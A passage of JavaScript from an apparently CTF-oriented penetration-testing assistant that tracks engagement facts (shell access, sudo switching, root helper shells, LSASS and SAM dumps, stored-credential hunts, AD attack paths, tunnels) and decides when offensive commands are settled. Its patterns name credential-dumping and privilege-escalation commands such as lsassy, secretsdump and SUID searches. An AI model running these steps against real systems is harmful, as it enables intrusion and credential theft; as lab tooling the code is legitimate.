    if (!sudoU || sudoU.toLowerCase() === 'root') return out;
    var sudoULow = sudoU.toLowerCase();
    out.sudoUser = sudoU;

    var valCreds = collectVals('credential.validated');
    var hasSuValidated = valCreds.some(function (v) {
      return v && String(v.service || '').toLowerCase() === 'su'
        && String(v.outcome || 'accepted').toLowerCase() !== 'rejected'
        && String(v.user || v.username || '').trim().toLowerCase() === sudoULow;
    });

    var fhVals = collectVals('foothold.linux');
    var shVals = collectVals('access.shell');
    var sshVals = collectVals('ssh.authenticated');

    var hasSshForSudoU = sshVals.some(function (v) {
      var u = String((v && (v.user || v.username || v.principal)) || '').trim().toLowerCase();
      return u && u === sudoULow;
    });
    var hasExplicitInteractive = fhVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && v.interactive === true && u === sudoULow;
    }) || shVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && v.interactive === true && u === sudoULow;
    });
    var hasNonProbeShellForSudoU = fhVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && !v.probe && u === sudoULow;
    }) || shVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && !v.probe && u === sudoULow;
    });
    var hasProbeOnly = (fhVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && v.probe === true && u === sudoULow;
    }) || shVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && v.probe === true && u === sudoULow;
    })) && !hasSshForSudoU && !hasExplicitInteractive;

    var hasInteractiveForSudoU = hasSshForSudoU || hasExplicitInteractive || (!hasSuValidated && hasNonProbeShellForSudoU);
    var hasDifferentShellUser = sshVals.some(function (v) {
      var u = String((v && (v.user || v.username || v.principal)) || '').trim().toLowerCase();
      return u && u !== sudoULow;
    }) || fhVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && !v.probe && u && u !== sudoULow;
    }) || shVals.some(function (v) {
      var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
      return v && !v.probe && u && u !== sudoULow;
    });

    var switchedViaSu = hasSuValidated
      || fhVals.some(function (v) {
        var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
        return v && v.method === 'su' && u === sudoULow;
      })
      || shVals.some(function (v) {
        var u = String((v && (v.user || v.identity)) || '').trim().toLowerCase();
        return v && v.via === 'su' && u === sudoULow;
      });

    out.hasInteractiveForSudoU = hasInteractiveForSudoU;
    out.switchedViaSu = switchedViaSu;
    out.needsSwitch = !hasInteractiveForSudoU && (hasSuValidated || hasProbeOnly || hasDifferentShellUser);
    return out;
  }

  function needsSwitchedSudoStep(facts) {
    return analyzeSudoSwitchState(facts).needsSwitch;
  }

  function hasNonTrivialWebPaths(facts) {
    if (!facts || typeof facts.values !== 'function') return false;
    var vals = (facts.values('web.content_map') || []).concat(facts.values('web.paths') || []);
    var pathList = [];
    vals.forEach(function (v) {
      if (!v) return;
      if (typeof v === 'string') { pathList.push(v); return; }
      ['paths', 'endpoints', 'urls', 'routes'].forEach(function (k) {
        if (Array.isArray(v[k])) v[k].forEach(function (p) { pathList.push(String(p || '')); });
      });
      if (v.path) pathList.push(String(v.path));
      if (v.url) pathList.push(String(v.url));
    });
    if (!pathList.length) return false;
    return pathList.some(function (rawP) {
      var p = String(rawP || '').trim().replace(/^https?:\/\/[^/]+/i, '');
      if (!p) return false;
      if (p.charAt(0) !== '/') p = '/' + p;
      if (p.indexOf('?') >= 0 || p.indexOf('=') >= 0) return true;
      if (/^\/(?:$|icons?(?:\/|$)|favicon\.ico$|robots\.txt$|sitemap\.xml$|css\/|js\/|fonts\/|images?\/|img\/|assets\/|static\/|media\/|server-status$|server-info$)/i.test(p)) return false;
      if (/\.(?:png|jpe?g|gif|svg|ico|css|woff2?|ttf|eot|map)$/i.test(p)) return false;
      return true;
    });
  }

  function isStockOsDefaultWebPage(facts) {
    if (!facts || typeof facts.values !== 'function' || hasNonTrivialWebPaths(facts)) return false;
    var parts = [];
    ['web.tech', 'web.title', 'web.server', 'web.headers', 'http.title', 'http.response', 'service.http', 'port:80', 'port:443'].forEach(function (fk) {
      (facts.values(fk) || []).forEach(function (v) {
        if (!v) return;
        parts.push(typeof v === 'string' ? v : JSON.stringify(v));
      });
    });
    var joined = parts.join(' ');
    if (!/(?:Apache2\s+(?:Ubuntu|Debian)\s+Default\s+Page|Welcome\s+to\s+nginx!|IIS\s+Windows\s+Server|Test\s+Page\s+for\s+(?:the\s+)?(?:Apache|CentOS|HTTP)\s+Server)/i.test(joined)) return false;
    if (/\b(?:php|aspx?|jsp|wordpress|wp-content|joomla|drupal|tomcat|jenkins|gitlab|grafana|django|flask|rails|laravel|cgi-bin)\b/i.test(joined)) return false;
    return true;
  }

  function hasNonNmapWebTechFact(facts, allScoped) {
    function isMeaningfulWebTechVal(wv) {
      if (!wv || wv.tool === 'nmap' || wv.tool === 'nmap-nse') return false;
      if (Array.isArray(wv.items) && wv.items.length > 0 && wv.items.every(function (it) { return it && it.name === 'content-type'; })) {
        return false;
      }
      return true;
    }
    var wtList = allScoped
      || (facts && facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts) ? facts._resolvedContext.allScopedFacts : null)
      || (facts && facts.facts)
      || [];
    if (wtList.length) {
      return wtList.some(function (wf) {
        if (!wf || wf.state !== 'supported' || wf.kind !== 'web.tech') return false;
        if (/^nmap/i.test(String(wf.source || ''))) return false;
        return isMeaningfulWebTechVal(wf.value || {});
      });
    }
    if (facts && typeof facts.values === 'function') {
      return (facts.values('web.tech') || []).some(isMeaningfulWebTechVal);
    }
    return false;
  }

  function hasUninspectedHighSignalWebPaths(facts) {
    if (!facts || typeof facts.values !== 'function') return false;
    var hasSpecificWebPayload = facts.has('web.manifest_disclosed') || facts.has('web.exposed_artifact')
      || facts.has('vuln.text4shell') || facts.has('exploit.versioned_banner');
    var factsArr = Array.isArray(facts.facts) ? facts.facts : [];
    if (!hasSpecificWebPayload && factsArr.some(function (f) { return f && f.state === 'supported' && /^(?:vuln|exploit)\./.test(f.kind || '') && f.kind !== 'exploit.versioned_banner'; })) {
      return false;
    }
    var cmList = (facts.values('web.content_map') || []).concat(facts.values('web.paths') || []);
    if (!cmList.length) return false;
    var pc = (root.OBOL && root.OBOL._parserCommon) || {};
    var interestingRe = pc._WEB_INTERESTING_RE || /\/(?:changelog|readme|search|version|admin|api|config|login|upload|backup)|\.git|\.env/i;
    var ignoredStatusRe = pc._IGNORED_WEB_STATUS_RE || /^(?:000|400|404|408|413|414|429|502|503|504)$/;
    var targets = [];
    for (var i = 0; i < cmList.length; i++) {
      var cm = cmList[i] || {};
      var pCodes = (cm.path_codes && typeof cm.path_codes === 'object') ? cm.path_codes : {};
      var pool = (Array.isArray(cm.interesting) && cm.interesting.length) ? cm.interesting : (Array.isArray(cm.paths) ? cm.paths : []);
      for (var j = 0; j < pool.length; j++) {
        var p = String(pool[j] || '').trim();
        if (!p || p === '/' || p.charAt(0) !== '/') continue;
        if (pc._isValidWebPath && !pc._isValidWebPath(p)) continue;
        var st = String(pCodes[p] || '').trim();
        if (st && (ignoredStatusRe.test(st) || /^(?:401|403|405|5\d\d)$/.test(st))) continue;
        if (!interestingRe.test(p)) continue;
        if (/^\/(?:index\.(?:html?|php|asp|aspx|jsp)|favicon\.ico|css|js|img|images|assets|static|fonts|icons)(?:\/|$)/i.test(p)) continue;
        var pNorm = p.toLowerCase().replace(/\/+$/, '');
        if (targets.indexOf(pNorm) < 0) targets.push(pNorm);
      }
    }
    if (!targets.length) return false;
    if (hasSpecificWebPayload) return false;
    var rc = facts._resolvedContext;
    var tgt = (rc && rc.target) || (facts.context && facts.context.target) || '';
    var eng = (rc && rc.engagement) || (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active());
    var acts = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    var inspected = {};
    for (var ai = 0; ai < acts.length; ai++) {
      var a = acts[ai];
      if (!a) continue;
      var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
      if (tgt && aTgt && aTgt !== tgt) continue;
      var aCmd = String(a.command || a.dispatch || '');
      if (!/\b(?:curl|wget|httpie|httpx|lynx)\b/i.test(aCmd)) continue;
      if (a.outcome && a.outcome.kind === 'environment-error') continue;
      if (/\bcurl:\s*\(\d+\)/.test(String(a.stdout || a.output || ''))) continue;
      var um, uRe = /https?:\/\/[^/\s'"]+(\/[^\s'"?#]*)/gi;
      while ((um = uRe.exec(aCmd)) !== null) {
        var up = String(um[1] || '').trim().toLowerCase().replace(/\/+$/, '');
        if (up && up !== '/') inspected[up] = 1;
      }
    }
    return targets.some(function (t) { return !inspected[t]; });
  }

  function needsInteractiveRootEntry(facts) {
    if (!facts || typeof facts.has !== 'function') return false;
    if (!facts.has('access.admin') && !facts.has('access.root')) return false;
    if (facts.has('objective.root_flag')) return false;
    var rc = facts._resolvedContext;
    var tgt = (rc && rc.target) || (facts.context && facts.context.target) || '';
    var eng = (rc && rc.engagement) || (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active());
    var acts = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    var helperBin = '';
    var hasReturnedToNonRootFact = false;
    ['access.root', 'access.admin', 'foothold.linux'].forEach(function (fk) {
      ((typeof facts.values === 'function' ? facts.values(fk) : null) || []).forEach(function (v) {
        if (!v) return;
        if (v.helper_bin && !helperBin) helperBin = String(v.helper_bin).trim();
        if (v.returned_to_nonroot) hasReturnedToNonRootFact = true;
      });
    });
    if (!helperBin) {
      for (var hi = 0; hi < acts.length; hi++) {
        var ha = acts[hi];
        if (!ha) continue;
        var haTgt = ha.target || (/^host:/.test(ha.scope || '') ? ha.scope.slice(5) : '');
        if (tgt && haTgt && haTgt !== tgt) continue;
        var hm = /(\/(?:tmp|var\/tmp|dev\/shm)\/(?:\.?root(?:bash|shell)|rootshell))\b/i.exec(String(ha.command || ha.dispatch || '') + '\n' + String(ha.stdout || ha.output || ''));
        if (hm && hm[1]) { helperBin = hm[1]; break; }
      }
    }
    if (!helperBin) return false;
    var sawProblemAfterInteractiveRoot = false;
    for (var ai = 0; ai < acts.length; ai++) {
      var act = acts[ai];
      if (!act) continue;
      var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (tgt && aTgt && aTgt !== tgt) continue;
      var aCmd = String(act.command || act.dispatch || '');
      var aOut = String(act.stdout || act.output || act.sample || '');
      var isNonRootFlagAttempt = ((act.action_id || act.actionId) === 'flag-hunt-root-linux' || (/\bfind\s+\/root\b/i.test(aCmd) && /(?:proof|root)\.txt/i.test(aCmd)))
        && /\buid=[1-9]\d*\(/.test(aOut) && !/\b(?:e?uid)=0\(/i.test(aOut) && !/^\s*root\s*$/im.test(aOut);
      if (isNonRootFlagAttempt) {
        sawProblemAfterInteractiveRoot = true;
        break;
      }
      var isInteractiveRootTurn = /(?:^|\r?\n)\s*(?:root@[A-Za-z0-9._-]+:[^\r\n]*#|(?:rootbash|rootshell|bash|sh)-[0-9.]+#)\s*/m.test(aOut)
        || (new RegExp('^\\s*' + helperBin.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + '\\s+-[A-Za-z]*p\\s*$', 'i').test(aCmd.trim()) && !/denied|no such file|not found/i.test(aOut));
      if (isInteractiveRootTurn) return false;
      var isOneShotHelper = /\s-[A-Za-z]*p[A-Za-z]*\s+-c\b/i.test(aCmd) && !/&&\s*\/(?:tmp|var\/tmp|dev\/shm)\/[^\r\n]+\s+-[A-Za-z]*p\b/i.test(aCmd) && aOut.indexOf('euid=0') >= 0;
      if (isOneShotHelper) {
        sawProblemAfterInteractiveRoot = true;
        break;
      }
    }
    return hasReturnedToNonRootFact || sawProblemAfterInteractiveRoot;
  }

  function hasHostScopedLsassFact(facts, targetIp) {
    if (!facts) return false;
    var tgt = String(targetIp || (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '').trim();
    var tgtScope = tgt ? ('host:' + tgt) : '';
    if (facts.has && facts.has('loot.lsass')) return true;
    var list = Array.isArray(facts.facts) ? facts.facts : [];
    for (var i = 0; i < list.length; i++) {
      var f = list[i];
      if (!f || f.state !== 'supported') continue;
      var v = f.value;
      if (!v || !(v.via === 'lsassy' || v.method === 'lsassy' || v.via === 'mimikatz' || v.via === 'pypykatz')) continue;
      if (!tgtScope || f.scope === tgtScope || f.scope === 'host:target' || (v.originHost && v.originHost === tgt)) return true;
    }
    return false;
  }

  function hasKeePassHashEvidence(facts) {
    if (!facts || typeof facts.values !== 'function') return false;
    var cands = (facts.values('hash.crackable') || []).concat(facts.values('hash.candidate') || []);
    for (var i = 0; i < cands.length; i++) {
      var v = cands[i];
      if (!v) continue;
      if (typeof v === 'string') {
        if (/\$keepass\$/i.test(v)) return true;
        continue;
      }
      var sig = [v.format, v.hash_type, v.hash, v.via, v.kind, v.mode].filter(Boolean).join(' ');
      if (/keepass|\$keepass\$|\b13400\b/i.test(sig)) return true;
    }
    return false;
  }

  // A command can declare it is answered once a fact exists (settled_by: [kind,…]), so a one-shot probe
  // drops out of the move after it has done its job: the switchless null-session probe disappears once
  // smb.null_session / smb.guest_session is proven, rather than nagging you to re-run it every render.
  function commandSettled(cmd, facts) {
    if (!facts || !cmd) return false;
    if (cmd.method === 'switched_sudo' && cmd.method_step === 1) {
      var swSt = analyzeSudoSwitchState(facts);
      return !swSt.sudoUser || swSt.hasInteractiveForSudoU;
    }
    var cmdRun = String((cmd && cmd.run) || '');
    if (/^\s*nxc\s+mssql\s+\{\{target\}\}\s+-u\s+\{\{user\}\}\s+-p\s+'?\{\{password\}\}'?\s*$/i.test(cmdRun)
      && (facts.has('mssql.authenticated') || facts.has('db.session'))
      && !facts.has('mssql.sysadmin') && !facts.has('db.admin')) {
      return true;
    }
    if (/(?:^|\s)--sam\b/i.test(cmdRun) && /(?:^|\s)--lsa\b/i.test(cmdRun) && (facts.has('loot.sam') || facts.has('loot.lsa'))) {
      return true;
    }
    if (/(?:^|\s)-M\s+lsassy\b/i.test(cmdRun) && hasHostScopedLsassFact(facts)) {
      return true;
    }
    if (cmdRun.indexOf('/.git/HEAD') >= 0 && (facts.has('http.exposed') || facts.has('web.exposed_artifact'))) {
      return true;
    }
    if (/^\s*nc\s+-nv\s+\{\{target\}\}\s+(?:1978|\{\{(?:service_)?port(?:\|1978)?\}\})\s*$/i.test(cmdRun) && facts.has('vuln.wifi_mouse')) {
      return true;
    }
    if (/^\s*nc\s+-nv\s+\{\{target\}\}\s+(?:9099|\{\{(?:service_)?port(?:\|9099)?\}\})\s*$/i.test(cmdRun) && facts.has('vuln.mobile_mouse')) {
      return true;
    }
    if (cmd.tool === 'sh' && /^\s*sudo\s+-l\s*$/i.test(cmdRun)
      && (facts.has('privesc.sudo_rights') || facts.has('privesc.sudo_binary') || facts.has('privesc.ld_preload'))) {
      return true;
    }
    if ((cmd.tool === 'uname' || /^\s*uname\s+(?:-r|-a)\s*$/i.test(cmdRun)) && /^\s*uname\s+(?:-r|-a)\s*$/i.test(cmdRun) && facts.has('host.kernel')) {
      return true;
    }
    if (/^\s*nc\s+-nv\s+\{\{target\}\}\s+3000\s*$/i.test(cmdRun) && (facts.has('vuln.aerospike') || facts.has('vuln.aerospike_udf'))) {
      return true;
    }
    if ((cmdRun.indexOf('nmap-nse.txt') >= 0 || cmdRun.indexOf('{{nmap_nse_scripts}}') >= 0) && facts.has('scan.nmap.nse')) {
      return true;
    }
    if (cmd.tool === 'nmap' && /^\s*nmap\s+-sV\s+-p22\b/i.test(cmdRun) && (facts.has('scan.nmap.version') || facts.has('ssh.banner'))) {
      return true;
    }
    if (cmd.method === 'discovery' && facts.has('adcs.vulnerable') && typeof facts.values === 'function'
        && (facts.values('adcs.vulnerable') || []).some(function (v) { return v && ((Array.isArray(v.esc) && v.esc.length > 0) || v.template || (Array.isArray(v.templates) && v.templates.length > 0)); })) {
      return true;
    }
    if ((cmdRun.indexOf('nmap-vuln.txt') >= 0 || /--script[=\s]+vuln\b/i.test(cmdRun)) && facts.has('scan.nmap.vuln')) {
      return true;
    }
    if (/^\s*find\s+\/\s+-perm\s+-4000\b/i.test(cmdRun) && (facts.has('privesc.path_hijack_candidate') || facts.has('privesc.custom_binary'))) {
      return true;
    }
    if (cmdRun.indexOf('strings {{suid_bin}}') >= 0 && facts.has('privesc.path_hijack_candidate')) {
      return true;
    }
    if ((/^cat\s+\/etc\/crontab\b/i.test(cmdRun) || cmdRun.indexOf('/path/to/writable-script.sh') >= 0) && (facts.values('privesc.cron_writable') || []).some(function (v) { return v && v.wildcard; })) {
      return true;
    }
    var scVals = typeof facts.values === 'function' ? (facts.values('privesc.stored_credentials') || []) : [];
    if (scVals.length > 0 && !facts.has('privesc.stored_creds')) {
      var scKinds = {};
      var hasSpecificScKinds = false;
      for (var sci = 0; sci < scVals.length; sci++) {
        var sck = scVals[sci] && scVals[sci].kinds;
        if (Array.isArray(sck) && sck.length > 0) {
          hasSpecificScKinds = true;
          for (var scj = 0; scj < sck.length; scj++) scKinds[String(sck[scj] || '').toLowerCase()] = 1;
        }
      }
      if (hasSpecificScKinds) {
        if (/^\s*cmdkey\s+\/list\s*$/i.test(cmdRun) && !scKinds.cmdkey) return true;
        if (/CurrentVersion\\+Winlogon"\s*$/i.test(cmdRun) && !scKinds.autologon) return true;
        if (/\*unattend\*\.xml/i.test(cmdRun) && !/cmdkey/i.test(cmdRun) && !scKinds.unattend && !scKinds.sysprep) return true;
        if (/\*mRemoteNG\*confCons\.xml/i.test(cmdRun) && !scKinds.mremoteng && !scKinds.rdp_file) return true;
        if (/Google\\+Chrome\\+User\*/i.test(cmdRun) && !scKinds.chrome) return true;
        if (/SimonTatham\\+PuTTY\\+Sessions/i.test(cmdRun) && !scKinds.putty) return true;
        if (/Martin Prikryl\\+WinSCP/i.test(cmdRun) && !scKinds.winscp) return true;
      }
    }
    var isScannerOrEntailedAuth = function (v) {
      if (!v || typeof v !== 'object') return false;
      var m = String(v.method || ''), t = String(v.tool || '');
      return /^(?:nxc|netexec|nxc-ssh-sudo|hydra|medusa|entailed-by-root)$/i.test(m)
        || /^(?:nxc|netexec|hydra|medusa)$/i.test(t);
    };
    var hasNonScannerFact = function (kind) {
      if (!facts.has(kind)) return false;
      if (typeof facts.values !== 'function') return true;
      var vals = facts.values(kind) || [];
      if (!vals.length) return true;
      return vals.some(function (v) { return !isScannerOrEntailedAuth(v); });
    };
    var sb = cmd.settled_by || cmd.settledBy; if (!sb || !sb.length) return false;
    for (var i = 0; i < sb.length; i++) {
      var s = sb[i];
      if (s === 'access.shell') {
        if (/\bssh\b/i.test(cmdRun)) {
          var cSeq = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
            ? facts._resolvedContext.allScopedFacts
            : (Array.isArray(facts.facts) ? facts.facts : []);
          if (cSeq.length) {
            var lastSshIdx = -1, lastCredOrKeyIdx = -1;
            for (var csi = 0; csi < cSeq.length; csi++) {
              var csf = cSeq[csi];
              if (!csf || (csf.state && csf.state !== 'supported')) continue;
              if (!isScannerOrEntailedAuth(csf.value) && (csf.kind === 'ssh.authenticated' || csf.kind === 'access.shell' || (!cmd.requires_admin && csf.kind === 'foothold.linux'))) {
                lastSshIdx = csi;
              } else if ((csf.kind === 'loot.ssh_key' || csf.kind === 'credential.ssh_key' || csf.kind === 'credential.available' || csf.kind === 'credential.plaintext' || csf.kind === 'credential.password')
                && csf.source !== 'cross-host-reuse'
                && !(csf.value && (csf.value.reuseHypothesis || csf.value.unvalidatedOnTarget || csf.value.speculativeCrossDomainReuse))) {
                lastCredOrKeyIdx = csi;
              }
            }
            if (lastSshIdx >= 0 && lastCredOrKeyIdx <= lastSshIdx) return true;
            continue;
          }
          if (hasNonScannerFact('ssh.authenticated') || hasNonScannerFact('access.shell') || (!cmd.requires_admin && hasNonScannerFact('foothold.linux'))) return true;
          continue;
        }
        if (hasNonScannerFact('access.shell') || (!cmd.requires_admin && hasNonScannerFact('foothold.linux'))) return true;
        continue;
      }
      if (s === 'access.admin_shell') {
        var hostHasAdmin = facts.has('access.admin') || facts.has('access.system');
        var isDaCmd = cmdRun.indexOf('{{dauser}}') >= 0 || cmdRun.indexOf('{{dahash}}') >= 0;
        var adminUserSet = {};
        (facts.values('access.admin') || []).forEach(function (av) {
          var au = String((av && (av.user || av.username || av.identity)) || '').trim().toLowerCase();
          if (au) adminUserSet[au.split('\\').pop().split('@')[0]] = 1;
        });
        var isKnownAdminUser = function (u) {
          var clean = String(u || '').trim().toLowerCase().split('\\').pop().split('@')[0];
          if (!clean) return false;
          if (/^administrator$/i.test(clean)) return true;
          if (isDaCmd) return false;
          return !!adminUserSet[clean];
        };
        var hasAdminShell = (facts.values('winrm.authenticated') || []).some(function (v) {
          return v && v.tool === 'evil-winrm' && (v.admin || isKnownAdminUser(v.user || v.username));
        }) || (facts.values('access.desktop') || []).some(function (v) {
          return v && (v.admin || isKnownAdminUser(v.user || v.identity) || /^(?:wmiexec|psexec|smbexec|atexec|dcomexec)$/i.test(String(v.session || '')));
        }) || (hasNonScannerFact('access.root') && (hasNonScannerFact('access.shell') || hasNonScannerFact('foothold.linux')));
        if (hasAdminShell) return true;
        continue;
      }
      if (s === 'hash.ntlm' && /\bimpacket-secretsdump\b/i.test(cmdRun) && /\s-sam\b/i.test(cmdRun)) {
        var hasParsedSam = (facts.values('loot.sam') || []).some(function (v) { return v && !v.unparsed_hive; });
        if (hasParsedSam) return true;
        continue;
      }
      if (s === 'ad.gpp_xml') {
        var hasGppXml = (facts.values('config.review') || []).some(function (v) { return v && v.kind === 'gpp_xml'; })
          || (facts.values('credential.candidate') || []).some(function (v) { return v && (v.kind === 'gpp_cpassword' || v.kind === 'gpp_plaintext'); });
        if (hasGppXml) return true;
        continue;
      }
      if (s === 'ad.gpp_cpassword') {
        var hasCpass = (facts.values('credential.candidate') || []).some(function (v) { return v && (v.kind === 'gpp_cpassword' || v.kind === 'gpp_plaintext'); });
        if (hasCpass) return true;
        continue;
      }
      if (s === 'objective.flag_located') {
        var isSessionLauncher = (!!CMD_ONHOST_SESSION[commandTool(cmd)] || sb.indexOf('access.desktop') >= 0 || sb.indexOf('access.shell') >= 0 || sb.indexOf('access.admin_shell') >= 0) && commandLocus(cmd) === 'onhost';
        if (isSessionLauncher) continue;
        var text = (cmd.run || '') + ' ' + (cmd.note || '');
        var isRoot = sb.indexOf('access.admin_shell') >= 0 || /(?:[*\\/.]|flag_path_)root\b|(?:[*\\/.]|flag_path_)proof\b|root\.txt|proof\.txt|root\/proof|Administrator(?:\.[A-Za-z0-9_-]+)?\\+Desktop/i.test(text);
        var isLocal = /(?:[*\\/.]|flag_path_)local\b|user\.txt|local\.txt|\*user\*\.txt|\buser flag\b/i.test(text);
        if (isRoot) {
          var hasRoot = (facts.values('objective.flag_located') || []).some(function (v) { return v && v.slot === 'root' && (!isSessionLauncher || v.on_host !== false); })
            || facts.has('objective.root_flag')
            || (!isSessionLauncher && facts.has('objective.flag_located_root'));
          if (hasRoot) return true;
          continue;
        }
        if (isLocal) {
          var hasLocal = (facts.values('objective.flag_located') || []).some(function (v) { return v && v.slot === 'local' && (!isSessionLauncher || v.on_host !== false); })
            || facts.has('objective.local_flag')
            || (!isSessionLauncher && facts.has('objective.flag_located_local'));
          if (hasLocal) return true;
          continue;
        }
        if (isSessionLauncher) {
          var hasOnHostLoc = (facts.values('objective.flag_located') || []).some(function (v) { return v && v.on_host !== false; });
          if (hasOnHostLoc) return true;
          continue;
        }
      }
      if (s === 'ad.group_joined' && facts.has('ad.attack_paths')) {
        var apVals = facts.values('ad.attack_paths') || [];
        var joinedMap = {};
        (facts.values('ad.group_joined') || []).forEach(function (jv) {
          if (jv && jv.group) joinedMap[String(jv.group).split('@')[0].trim().toLowerCase()] = 1;
        });
        var groupHops = [];
        for (var p = 0; p < apVals.length; p++) {
          var hops = (apVals[p] && apVals[p].path) || [];
          for (var h = 0; h < hops.length; h++) {
            var hop = hops[h];
            if (!hop || /^memberof$/i.test(String(hop.edge || ''))) continue;
            var isGrp = /group/i.test(String(hop.to_kind || '')) || /^add(?:member|self)$/i.test(String(hop.edge || ''));
            if (!isGrp && !hop.to_kind && hop.to && !/^getchanges/i.test(String(hop.edge || ''))) {
              var shortTo = String(hop.to).split('@')[0].trim();
              var domPart = String(hop.to).indexOf('@') >= 0 ? String(hop.to).split('@')[1].trim() : '';
              if (shortTo && (!domPart || shortTo.toLowerCase() !== domPart.toLowerCase()) && shortTo.indexOf('.') < 0) isGrp = true;
            }
            if (isGrp && hop.to) groupHops.push(String(hop.to).split('@')[0].trim().toLowerCase());
          }
          if (groupHops.length || hops.length) break;
        }
        if (groupHops.length > 0) {
          var allJoined = groupHops.every(function (gn) { return !!joinedMap[gn]; });
          if (allJoined) return true;
          continue;
        }
      }
      if (s === 'pivot.tunnel.active') {
        var curTgtPta = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
        var ptaVals = (typeof facts.values === 'function') ? (facts.values('pivot.tunnel.active') || []) : [];
        if (ptaVals.length) {
          var isLigoloConsoleCmd = cmd.tool === 'ligolo-ng';
          var ptaHit = ptaVals.some(function (pv) {
            if (!pv) return false;
            if (isLigoloConsoleCmd && pv.type && pv.type !== 'ligolo') return false;
            return !curTgtPta || !pv.pivot || pv.pivot === curTgtPta;
          });
          if (ptaHit) return true;
          continue;
        }
      }
      if (s === 'web.tech') {
        if (hasNonNmapWebTechFact(facts)) return true;
        continue;
      }
      if (facts.has(s)) return true;
    }
    return false;
  }

  function isTargetDomainController(facts) {
    if (!facts || !facts.has) return false;
    var tgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
    var tgtScope = tgt ? ('host:' + tgt) : '';
    var fList = Array.isArray(facts.facts) ? facts.facts : [];
    var isNonCausalKind = function (kind) {
      if (!fList.length) return facts.has(kind);
      return fList.some(function (f) {
        if (!f || f.state !== 'supported' || f.kind !== kind) return false;
        if (tgtScope && f.scope && f.scope !== tgtScope && f.scope !== 'host:target') return false;
        return !(f.value && f.value.via === 'causal-entailment');
      });
    };
    if (isNonCausalKind('ad.domain_controller') || isNonCausalKind('kerberos.reachable') || isNonCausalKind('port:88')) return true;
    var hasPortScan = facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.version') || facts.has('scan.nmap.full');
    var hasNonCausalDcPort = isNonCausalKind('port:389') || isNonCausalKind('port:636') || isNonCausalKind('port:3268') || isNonCausalKind('port:3269') || isNonCausalKind('port:9389');
    if (hasPortScan && hasNonCausalDcPort) return true;
    // Ignore speculative ad.dc_candidate on a multi-port nmap-scanned host that lacks DC ports, SYSVOL/NETLOGON, and a DC hostname
    var openCount = 0;
    if (hasPortScan && typeof facts.values === 'function') {
      (facts.values('ports.open') || []).forEach(function (pv) {
        if (pv && Array.isArray(pv.ports)) openCount = Math.max(openCount, pv.ports.length);
      });
    }
    var hasSysvolOrDcName = typeof facts.values === 'function' && (
      (facts.values('smb.shares') || []).some(function (sv) {
        return sv && Array.isArray(sv.shares) && sv.shares.some(function (el) {
          return /^(?:sysvol|netlogon)$/i.test(String((el && (el.name || el.share)) || el || ''));
        });
      })
      || (facts.values('host.hostname') || []).some(function (hv) {
        return hv && /^(?:[a-z0-9]+[-_])?dc\d*(?:[-_][a-z0-9]+)?$/i.test(String(hv.name || hv.hostname || '').trim());
      })
    );
    if (fList.length) {
      var hostDcMatch = fList.some(function (f) {
        if (!f || f.state !== 'supported' || f.kind !== 'ad.dc_candidate') return false;
        if (f.value && f.value.via === 'causal-entailment') return false;
        if (hasPortScan && !hasNonCausalDcPort && openCount >= 3 && !hasSysvolOrDcName) return false;
        if (tgt && f.scope === 'host:' + tgt) return true;
        if (tgt && f.value && f.value.ip) return f.value.ip === tgt;
        return !hasPortScan && /^host:/i.test(f.scope || '');
      });
      if (hostDcMatch) return true;
    }
    if (hasPortScan) {
      return hasNonCausalDcPort;
    }
    return isNonCausalKind('ad.dc_candidate');
  }

  function isLatfpDisabled(facts) {
    if (!facts || typeof facts.values !== 'function') return false;
    return (facts.values('config.review') || []).some(function (v) {
      return v && v.kind === 'uac_token_filter_policy' && (v.disabled === true || Number(v.value) === 1);
    });
  }

  function isUacFilteredAdmin(facts) {
    if (!facts || typeof facts.has !== 'function' || typeof facts.values !== 'function') return false;
    if (!facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')) return false;
    if (isLatfpDisabled(facts)) return false;
    var admVals = facts.values('access.admin') || [];
    if (!admVals.length) return false;
    return admVals.every(function (v) {
      return v && (v.uac_filtered === true || String(v.service || v.method || '').toLowerCase().indexOf('rdp') >= 0);
    });
  }
  var isRdpOnlyUacFilteredAdmin = isUacFilteredAdmin;

  function isWinrmSslOnly(facts) {
    if (!facts || typeof facts.has !== 'function') return false;
    var winrmVals = typeof facts.values === 'function' ? (facts.values('winrm.reachable') || []) : [];
    var portList = (root.OBOL && root.OBOL.command && typeof root.OBOL.command.openPorts === 'function')
      ? root.OBOL.command.openPorts(facts) : [];
    var has5985 = facts.has('port:5985') || facts.has('host.winrm_enabled')
      || portList.indexOf(5985) >= 0
      || winrmVals.some(function (v) { return Number(v && v.port) === 5985; });
    if (has5985) return false;
    return facts.has('port:5986')
      || portList.indexOf(5986) >= 0
      || winrmVals.some(function (v) { return Number(v && v.port) === 5986 || /ssl|wsmans/i.test(String((v && v.service) || '')); });
  }

  function vcHostMeta(facts) {
    var rc = facts && facts._resolvedContext;
    var vcTgt = (facts && facts.context && facts.context.target) || (rc && rc.target) || '';
